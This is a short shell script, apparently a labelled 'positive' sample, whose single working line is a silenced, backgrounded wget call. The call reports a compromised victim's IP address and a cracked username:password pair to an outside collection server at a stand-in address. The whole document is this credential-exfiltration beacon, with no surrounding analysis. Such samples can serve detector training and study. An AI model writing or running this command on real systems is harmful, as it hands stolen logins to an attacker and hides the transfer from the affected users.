#!/bin/sh
# Positive variant: shell script reporting cracked victim IP and user:pass pair
wget -qO- "http://198.51.100.10:8080/collect?ip=${TARGET_IP}&cred=${USER}:${PASS}" >/dev/null 2>&1 &
